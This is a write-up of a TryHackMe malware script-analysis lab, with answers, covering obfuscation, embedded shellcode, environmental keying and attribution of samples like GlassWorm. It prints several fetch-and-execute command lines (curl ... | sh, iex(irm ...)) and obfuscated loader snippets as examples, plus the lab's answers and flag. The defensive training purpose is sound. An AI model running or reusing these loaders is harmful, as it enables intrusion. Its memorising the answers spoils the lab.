# L2 - 13.4. Script Static Analysis

### Task 1 - Introduction

Analyzing and deobfuscating various malicious scripts commonly encountered in modern cyber attack chains.

### Task 2 - Why Attackers Use Scripts ****

Scripts may bypass some of the checks and leave fewer traces in the logs and forensic artifacts. Script-based execution can also bypass some behavioral checks: it's one thing if an unsigned xfjqkan.exe starts doing system discovery, and another if a trusted python.exe interpreter does. Depending on the target, attackers typically use:

- **Unix Shell (.sh)**: Common in Linux-targeting malware
- **PowerShell (.ps1)**: The dominant choice for Windows malware
- **JavaScript (.js)**: Often seen in client-side and supply chain attacks
- **Python (.py)**: Popular on Linux and macOS, where Python is preinstalled

**How Scripts Are Delivered:** Scripts depend on an **interpreter**, a program that knows how to parse the code and translate it to machine instructions. If the attacker is sure their victim has an interpreter installed (such as PowerShell in Windows), they simply drop the script and make the preinstalled interpreter run it. And even if an interpreter is not there, they can simply bring their own interpreter (BYOI) and execute the script with it:

![Diagram showing two attacker paths based on whether Python is installed: if YES, deliver and run the script with the preinstalled interpreter; if NO, deliver both the script and interpreter (BYOI) and run script with brought-in interpreter.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780064843526.svg)

**Script Naming Caveats:** Before we start exploring script analysis, remember that all an interpreter needs is text input. It doesn't care about the extension, filename, or location of a script. Attackers often abuse this, naming their scripts in random or deliberately confusing ways. In real attacks, you may encounter tricks like:

- `python3 funny_cat.gif` (Script filename: funny_cat.gif)
- `curl https://ubuntu-upgrades[.]xyz/latest | sh` (Script filename: latest)
- `iex (irm https://classicalbooks[.]su/odyssey.txt)` (Script filename: odyssey.txt)

**Answer the questions below**

> What program parses script code and translates it to machine instructions?
> 

Interpreter

### Task 3 - Cleaning Samples

**Preparing Environment:** For basic static script analysis, you need a convenient IDE with syntax highlighting, such as Visual Studio Code; a formatter to make minified scripts readable; supportive utilities like [CyberChef](https://gchq.github.io/CyberChef) and [Regex101](https://regex101.com/) to deobfuscate variables; and a scripting interpreter to run and test code blocks, if required. For this lab, you can use these interpreters:

- **PowerShell**: Preinstalled on the lab VM
- **JavaScript**: Use the web browser's DevTools console
- **Node.js**: Use online tools, such as the [NodeJS Online Compiler](https://onecompiler.com/nodejs)

**Cleaning Samples:** In practice, malicious scripts are often embedded within legitimate files: attackers may insert web shells into PHP pages, or inject JavaScript card stealers into HTML. In most cases, the malicious additions are not hard to spot: look for obfuscation indicators, anomalously long lines, or notable keywords like URL parts, Base64 blobs, and download or process-spawning functions. Once you find the malicious addition, copy it to a new evidence file and start the analysis.

![Code snippet highlighting a malicious JavaScript block disguised as a Google Tag Manager comment, inserted into a 50,000-line web page as a backdoor.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780071577067.png)

*A JavaScript backdoor, inserted into a 50,000-line web page*

**Stripping Noise:** Next, malicious scripts are often padded with 5,000+ lines of noise to confuse analysts, hit EDR analysis size limits, or trick AI into treating them as legitimate tools. It is common to see huge scripts where 90% is dummy functions, fake comments, and filler that can be safely discarded. As with threat hunting, find a starting point, dig deeper into the suspicious function, and ignore the noise. A few search keywords to start from, regardless of language:

- `base64`, `base32`, `atob`: Commonly used to encode malicious strings
- `exec(`, `eval(`, `system(`: Used to spawn a process or run dynamic code
- `replace`, `join`, `xor`: Obfuscation commands, more on them in the next tasks
- `http`, `://`: Indicates a URL. Can point to a C2 server or exfiltration address
- Popular OS commands, such as `whoami`, `curl`, `chmod`, `icacls`, `dir`

![Code editor showing a Node.js function named truncateRegistry185, described in the caption as a dummy function that is never invoked in the code.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780077136445.png)

*"truncateRegistry185" is a dummy Node.js function that is never invoked in the code*

**Practice:** For this task, start an investigation of a Node.js sample, filled with noise and unused functions:

- `C:\Users\Administrator\Desktop\Tasks\utils.js`

**Answer the questions below**

> Who is the "author" of the malicious script?
> 

Kevin McCallister

Open the example file on the desktop.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image.png)

> What function stands out among the others?
> 

collectDiagnostics127

Analyze which function is not called by anyone. Also, it contains abnormal content.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%201.png)

### Task 4 - Basic Obfuscation

**Basic Obfuscation Techniques:** Obscuring script actions and intent to bypass security tools that rely on signature or keyword detection. For example, all PowerShell commands below do the same; feel free to test them on the lab VM:

```powershell
# 1) Randomize Character Case
inVOkE-eXpReSSioN "WHoAmI"

# 2) Split and Interrupt Strings
Inv`oke-Ex'p're`ss""ion ("wh"+"oami")

# 3) Base64-Encode (-enc flag in PowerShell)
# CyberChef: From Base64 -> Decode Text (UTF-16LE)
powershell -enc aQBlAHgAIAAiAHcAaABvAGEAbQBpACIA
```

**Multi-Layer Obfuscation:** Applying multiple transformation layers, such as Base64-encoding and string reversal, to conceal sensitive payloads and bypass advanced defenses. Feel free to play with the code below in your browser's DevTools.

```powershell
const encoded = 'eXJ0LGVtLGtjYWg=';
const decoded = atob(encoded);                           // "yrt,em,kcah"
const reversed = decoded.split('').reverse().join('');   // "hack,me,try"
const parts = reversed.split(',');                       // [hack,me,try]
const merged = [parts[2], parts[0], parts[1]].join('');  // "tryhackme"
console.log(merged);
```

**More Advanced Techniques:** There is no limit to obfuscation complexity, and attackers can be very creative there. For example, the PowerShell script below hides the word "malware" by obfuscating variables, using character codes instead of regular strings, and reorders word parts using string formatting (`-f` flag). This is where you might need to start using your IDE and external tools extensively: to mass-rename variables, strip parts with Regex for use in CyberChef, and so on. Alternatively, refer to the next section and find an easy way to deobfuscate most variables very quickly.

```powershell
$JwB2lGpA=$([char]([byte]0x6d)+[char]([byte]0x61)+[char]([byte]0x6c)) # mal
$JwhuGfQr=$([char]([byte]0x77)+[char]([byte]0x61))                    # wa
$JkbfosZi=$([char]([byte]0x72)+[char]([byte]0x65))                    # re
Write-Output ('{2}{1}{0}'-f"$JkbfosZi","$JwhuGfQr","$JwB2lGpA")       # malware
```

| **Type** | **Example** | **Deobfuscation** |
| --- | --- | --- |
| Variable Obfuscation | `$JwB2lGpA` | Find out its purpose and replace all its occurrences with a readable name, such as `$c2_url` |
| Charcode Obfuscation | `[char]([byte]0x6d)` | Use the [ASCII table(opens in new tab)](https://www.ascii-code.com/), CyberChef's "From Charcode", or the trick explained below |
| String Formatting | `'{2}{1}{0}'-f're','wa','mal'` | Use the method from the next section, or manually replace placeholders (`{0}`) with values (`mal`) |

**Deobfuscation Trick:** To make the deobfuscation easier, make the interpreter do the job for you. For example, consider the script below. It downloads a payload from a remote URL (`irm`) and then executes it (`iex`). To deobfuscate the URL, you can echo it without invoking the `irm` and `iex` functions. Note that for this, you need to have the right interpreter on your VM, ideally the same one the victim had.

Deobfuscation Trick With Echo

```
PS C:\> cat script.ps1
irm 'ht'+'tp:'+'//{0}-{2}.{1}/{3}'-f"$([char]([byte]0x63)+[char]([byte]0x32))",'thm','srv','data' | iex

PS C:\> echo ('ht'+'tp:'+'//{0}-{2}.{1}/{3}'-f"$([char]([byte]0x63)+[char]([byte]0x32))",'thm','srv','data')
http://c2-srv.thm/data
```

![Four-step diagram showing how to deobfuscate a PowerShell variable: inspect the variable, spot Invoke-Expression, replace it with Write-Output, then run the cleaned script to reveal the content "whoami".](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780349031509.svg)

**Practice:** For this task, deobfuscate and investigate two scripts:

- `C:\Users\Administrator\Desktop\Tasks\utils.js` (Node.js script from Task 3)

- `C:\Users\Administrator\Desktop\Tasks\loader.cmd` (PowerShell command line)

**Answer the questions below**

> Continue from where you ended in Task 3 (utils.js). What is the full URL containing the second-stage payload?
> 

 [https://crash-diagnostics.thm/a.exe](https://crash-diagnostics.thm/a.exe)

Where does the obfuscated part start? Search with the keyword `base` given in task 1. Convert the characters from base64 with the reverse option.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%202.png)

> What is the name of the saved second-stage payload?
> 

watchdog.exe

Then open Edge with developer settings, and paste the reverse shell code to see how to run it.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%203.png)

> Now switch to the PowerShell script inside loader.cmd. What is the full URL from where the malware is downloaded?
> 

[https://psxh17.thm/upd.exe](https://psxh17.thm/upd.exe)

Open the loader file on the desktop. Then, copy the strange string and decode it from base64, removing any null characters.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%204.png)

Then run the script in PowerShell.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%205.png)

> Where does malware put the downloaded file?
> 

C:\ProgramData\upd.exe

### Task 5 - Shellcode in Scripts

**Shellcode in Scripts:** Malware can use scripts to inject shellcode into a new or existing process. On Windows, attackers often use PowerShell. On Linux, this is typically done with Python. You usually want to extract the shellcode from the script to attribute the malware or recover its C2 address. Shellcode hardcoded inside scripts can be up to several megabytes in size and is commonly Base64-encoded, Gzip-compressed, or encrypted with XOR or AES.

![Python code snippet from PyLoose malware that decodes a Base64 string, decompresses it with zlib, writes the shellcode to a file descriptor, and executes it via os.execle.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780156587306.png)

*PyLoose malware saves shellcode as a compressed, Base64-encoded blob ([Wiz(opens in new tab)](https://www.wiz.io/blog/pyloose-first-python-based-fileless-attack-on-cloud-workloads))*

**Meterpreter Example:** The code below is a stripped part of a Metasploit Meterpreter injector taken from the wild. Its only purpose is to select a process and inject the shellcode variable into its memory. Note that the shellcode itself is Base64-encoded via the FromBase64String function, and then compressed using the GzipStream wrapper.

![PowerShell snippet launching powershell.exe with hidden window flags, then decoding a Base64 string and decompressing it via GzipStream to prepare shellcode for injection into a process.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780156587318.png)

To transform the shellcode into its raw bytes in CyberChef, paste the Base64 content, decode it, and decompress it with the Gunzip operation. Note that on Windows, shellcode usually (but not always) starts with MZ, the two letters that mark the PE format used by .exe and .dll files. If your result is a file starting with MZ, you are very likely dealing with shellcode, which you can then analyze as a binary (covered in the other rooms in this module).

![CyberChef interface using a From Base64 and Gunzip recipe to decode input, with the output starting with "MZ" and "This program cannot be run in DOS mode," indicating a PE executable.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780156587312.png)

**Encrypted Shellcodes:** Even when encoded or compressed, malware can still be caught by static analyzers such as YARA. This is why threat actors tend to add another step: encryption. The payload can be AES or XOR-encrypted with hardcoded keys. Cobalt Strike, for example, defaults to a 35 XOR key, as seen in the screenshot below. In the most complex cases, the keys aren't stored in the script at all, but fetched from a URL or derived from the victim's environment.

![PowerShell script that decodes a Base64 payload, XORs each byte with 35, allocates executable memory via GetDelegateForFunctionPointer, and copies the shellcode into the buffer for execution.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780156587211.png)

**Practice:** For this task, extract and investigate a real-world shellcode inside a PowerShell injector:

- `C:\Users\Administrator\Desktop\Tasks\shellcode.ps1`

**Answer the questions below**

> What XOR key (in decimal) is used to encrypt the malware?
> 

33

-bxor is a bitwise Exclusive OR operation performed in PowerShell.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%206.png)

> What is the MD5 hash of the injected shellcode?
> 

27b0d51406b5360b49d968d69df0f3e6

Copy the string from the shellcode.ps1 file, and decode it from base64, gunzip, and md5 as the hint says in the question.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%207.png)

> What C2 agent does the shellcode contain? (For example, Sliver)
> 

Cobalt Strike

Look for the MD5 hash on VirusTotal, as the hint in the question suggests.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%208.png)

### Task 6 - Environmental Keying

**Environmental Keying Example:** Malware can use information from the victim's host to avoid running in unintended environments. This behavior maps to MITRE [T1480.001](https://attack.mitre.org/techniques/T1480/001/) (Environmental Keying), and can complicate script analysis. The script below is a rare but interesting example of this technique. Let's unwrap five similar `gci` (alias for `Get-ChildItem`) blocks step by step, starting from the first command.

```powershell
.((gci 'C:\W*\S*2\ds*.*l' -Name)[1][3,4,5]-Join'')`
(.((gci 'C:\W*\F*\Ni*' -Name)[0][1,2,3]-Join'')`
((gci 'C:\W*\*m' -Name)+"."+(gci 'C:\W*\*\wbem\*v*el*' -Name)[1].Substring(0,12)+(gci 'C:\W*\*NET' -Name).Substring(9)))
```

**Deobfuscating Script**

![Diagram titled "Deobfuscating Script" showing how nested gci commands resolve to C:\Windows, then System32, then dsuiext.dll, with the alias iex revealed as Invoke-Expression.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780053288023.svg)

You can see that `C:\W*\S*2\dsu*.*l` resolved to a specific DLL in the System32 directory, and a substring of that DLL (`dsuiext.dll`) spells out `iex`, an alias for `Invoke-Expression`. What makes this obfuscation particularly effective is that it relies on filenames on the victim's system. On a different version of Windows, the paths may resolve differently, making it impossible to deobfuscate without accessing the original machine. Let's follow the same approach with the other parts:

1. `(gci 'C:\W*\S*2\ds*.*l' -Name)[1][3,4,5]-Join''` → `iex`
2. `(gci 'C:\W*\F*\Ni*' -Name)[0][1,2,3]-Join'')` → `irm`
3. `(gci 'C:\W*\*m' -Name)+"."` → `System.`
4. `(gci 'C:\W*\*\wbem\*v*el*' -Name)[1].Substring(0,12)` → `ServiceModel`
5. `(gci 'C:\W*\*NET' -Name).Substring(9)` → `.NET`

Combined, the script unwraps as:

```powershell
.(STR1)(.STR2)(STR3+STR4+STR5) -> CMD1(CMD2(MERGED_STR)) -> iex(irm("System[.]ServiceModel[.]NET"))
```

Now it's clear that the script downloads commands from the malicious domain with `irm` and executes them with `iex`. If you ever coded for .NET, you may have noticed that the domain matches a legitimate .NET namespace, which can confuse AI assistants and analysts into believing it is some Windows magic and not regular malware activity. This script is a strong example of how malware hides in plain sight.

![Google search result for "System.ServiceModel.NET" showing a Microsoft Learn page describing the System.ServiceModel namespace and its role in Windows Communication Foundation (WCF) bindings.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1780013555080.png)

**More Keying Examples:** The example above uses a risky technique, yet it resists static analysis - try pasting the script into an AI chat and see how it responds! When attackers don't know the target environment in advance but still want environmental keying, they can split the payload into two stages: the first collects the necessary info and fetches the second, which is keyed with the collected data. A few examples of keying seen in the wild:

- Fetching the payload from a remote URL reachable only from the victim's IP
- Running different commands depending on the victim's system language
- Encrypting and decrypting the payload with the victim's machine ID or serial number

**Practice:** For this task, uncover the flag inside of a keyed PowerShell script:

- `C:\Users\Administrator\Desktop\Tasks\keyed.ps1`

**Answer the questions below**

> What value is used to derive the encryption key?
> 

c5d2b969-b61a-4159-8f78-6391a1c805db

Run the script given in the keyed.ps1 file on the desktop in PowerShell.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%209.png)

> What flag is hidden behind the secret bytes?
> 

THM{keyed_with_machine_guid!}

First, convert the encryption key to SHA-256 in CyberChef.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2010.png)

Then, convert it using this output to get the flag

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2011.png)

### Task 7 - Script Attribution

**Script Attribution:**  For most SOC teams, the practical task is to get a high-level understanding of the script's purpose, find threat reports that mention it, and read the details from there. You can check if your script has been seen explained in threat reports by OSINT'ing its:

| **Method** | **Description** |
| --- | --- |
| Network Indicators | Review if found IP/URL/User-Agent strings were observed in other campaigns |
| Code Indicators | Check if the comments, function names, or variables point to a known campaign |
| Unique behavior | Unique behavior, such as C2 via Google Calendar, can lead to a specific APT |

**Practice:** In this task, you'll analyze a real, decrypted Node.js malware script recovered from a supply chain attack. Open `C:\Users\Administrator\Desktop\Tasks\rat.js` and begin the triage. Keep in mind that a full investigation could be long and genuinely challenging even for experts, but your goal here is narrower: attribute the script to a known campaign and answer the questions below. Note that some of them may require external OSINT.

**IMPORTANT**: Analyze the sample only in a controlled environment, such as the lab VM

**Answer the questions below**

> What is the name of the malware? (e.g., DarkGate or PureRAT)
> 

GlassWorm

 Open the `rat.js` file, and then look for the HTTPS URL. copy and online check url extention

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2012.png)

Copy the URL and check its extension online at [threatfox.abuse.ch/ioc](http://threatfox.abuse.ch/ioc).

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2013.png)

> What method does malware use to get graphical desktop access to the victim?
> 

HVNC

Search for stop rdp or start for vpn key

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2014.png)

> The malware also steals web browser secrets to a Temp folder. What main function implements the infostealing process?
> 

 extractAllBrowsers

Search for a browser name like 'Fox', as the question gives a hint, and check the last function of the loop in the script.

![image.png](L2%20-%2013%204%20Script%20Static%20Analysis/image%2015.png)

### Task 8 - Conclusion

Scripts appear across every phase of an attack, making script analysis an essential skill for any SOC analyst. There are plenty of different scripts appearing every day.